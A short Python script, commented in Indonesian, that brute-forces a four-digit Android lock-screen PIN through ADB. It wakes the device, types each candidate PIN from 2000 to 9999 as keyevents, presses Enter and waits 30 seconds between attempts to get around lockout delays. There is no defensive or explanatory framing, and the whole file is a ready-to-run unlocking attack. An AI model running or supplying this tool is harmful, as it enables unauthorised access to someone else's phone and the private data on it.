import os
import time
import sys

def wake_device():
    # Bangunkan layar secara penuh
    os.system('adb shell input keyevent KEYCODE_POWER')
    time.sleep(2)
    os.system('adb shell input keyevent KEYCODE_WAKEUP')
    time.sleep(2)
    os.system('adb shell input keyevent KEYCODE_MENU')  # Pastikan layar kunci aktif

def send_pin(pin):
    # Mengirim PIN digit per digit (lebih stabil)
    pin_str = str(pin).zfill(4)  # Pastikan 4 digit
    for digit in pin_str:
        os.system(f'adb shell input keyevent KEYCODE_{digit.upper()}')  # Kirim digit
    time.sleep(1)
    os.system('adb shell input keyevent KEYCODE_ENTER')  # Tekan Enter

def brute_force_pin():
    print("[!] Memulai brute force PIN (dengan delay 30 detik antar PIN)")
    
    for pin in range(2000, 10000):
        try:
            wake_device()  # Bangunkan ulang perangkat
            print(f"\n[+] Mencoba PIN: {pin}")
            send_pin(pin)
            time.sleep(30)  # Delay 30 detik antar PIN
            
            # Cek apakah PIN valid (opsional)
            # Tambahkan logika cek respons perangkat jika memungkinkan
            
        except Exception as e:
            print(f"[!] Error: {e}")
            print("[!] Mencoba PIN berikutnya...")
            continue

        # Tambahkan pengecekan manual jika ingin berhenti
        if input("Tekan 'q' untuk berhenti, Enter untuk lanjut: ").lower() == 'q':
            print("[!] Menghentikan brute force...")
            break

if __name__ == "__main__":
    brute_force_pin()
